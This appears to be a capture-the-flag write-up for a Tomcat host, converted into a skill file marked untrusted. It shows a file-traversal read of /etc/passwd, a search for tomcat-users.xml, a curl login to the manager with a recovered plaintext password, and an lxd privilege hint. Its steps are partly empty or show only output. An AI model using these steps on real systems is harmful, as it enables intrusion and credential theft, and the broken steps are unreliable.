---
id: challenge-walkthrough-67bb71
name: Walkthrough (6d2db5)
description: 1, Recon port scan 22/tcp ssh 80/tcp http 8080/tcp http web-content scan very sadly, we did not get anything useful and no existed sub-domain. In the main page only have a useful url http://megahosting.htb/news.php?file=statement And we successfully get the File traversal vulnerability And when we come to the port 8080, there is a tomcat service Then we can successfully login to admin dashboard. And we can find the version of tomcat Apache Tomcat/9.0.31 (Ubuntu) Important: Remote Code Execution via session persistence CVE-2020-9484 The user tomcat has admin-gui, but not manager-gui, which mean
category: misc
triggers: [walkthrough, general, ctf 11]
tools: [curl, file, john]
artifacts: [.xml]
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: jesusgavancho-ctf11-3054addd383e
source_type: challenge
version: 1.0.0
level: technique
depends_on: [misc-category-overview]
references: [skill:misc-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# Walkthrough

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-ctf11-3054addd383e.json` (`TECH-2DE06B395A292E35`)
**Source validation:** `imported`

## When to use

- Walkthrough
- general
- CTF 11

## Steps

### 1. Documented command 1

Run the documented command 1 and inspect its output.

```bash
/etc/passwd
root:x:0:0:root:/root:/bin/bash
......
tomcat:x:997:997::/opt/tomcat:/bin/false
mysql:x:112:120:MySQL Server,,,:/nonexistent:/bin/false
ash:x:1000:1000:clive:/home/ash:/bin/bash
```

### 2. Documented command 2

Run the documented command 2 and inspect its output.

**Expected:** NOTE: For security reasons, using the manager webapp is restricted to users with role "manager-gui". The host-manager webapp is restricted to users with role "admin-gui". Users are defined in `/etc/tomcat9/tomcat-users.xml`.

### 3. Documented command 3

Run the documented command 3 and inspect its output.

```bash
find / -name tomcat-users.xml

/usr/share/tomcat9/etc/tomcat-users.xml
/etc/tomcat9/tomcat-users.xml
```

### 4. Documented command 4

Run the documented command 4 and inspect its output. Documented artifact:

### 5. Documented command 5

Run the documented command 5 and inspect its output.

```bash
curl -u 'tomcat:$3cureP4s5w0rd123!' http://{target_ip}:8080/manager/text/list

OK - Listed applications for virtual host [localhost]
/:running:0:ROOT
/examples:running:0:/usr/share/tomcat9-examples/examples
/host-manager:running:1:/usr/share/tomcat9-admin/host-manager
/manager:running:0:/usr/share/tomcat9-admin/manager
/docs:running:0:/usr/share/tomcat9-docs/docs
```

### 6. Documented command 6

Run the documented command 6 and inspect its output.

**Expected:** uid=1000(ash) gid=1000(ash) groups=1000(ash),4(adm),24(cdrom),30(dip),46(plugdev),116(lxd)

## Placeholders to review

`ROOT`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
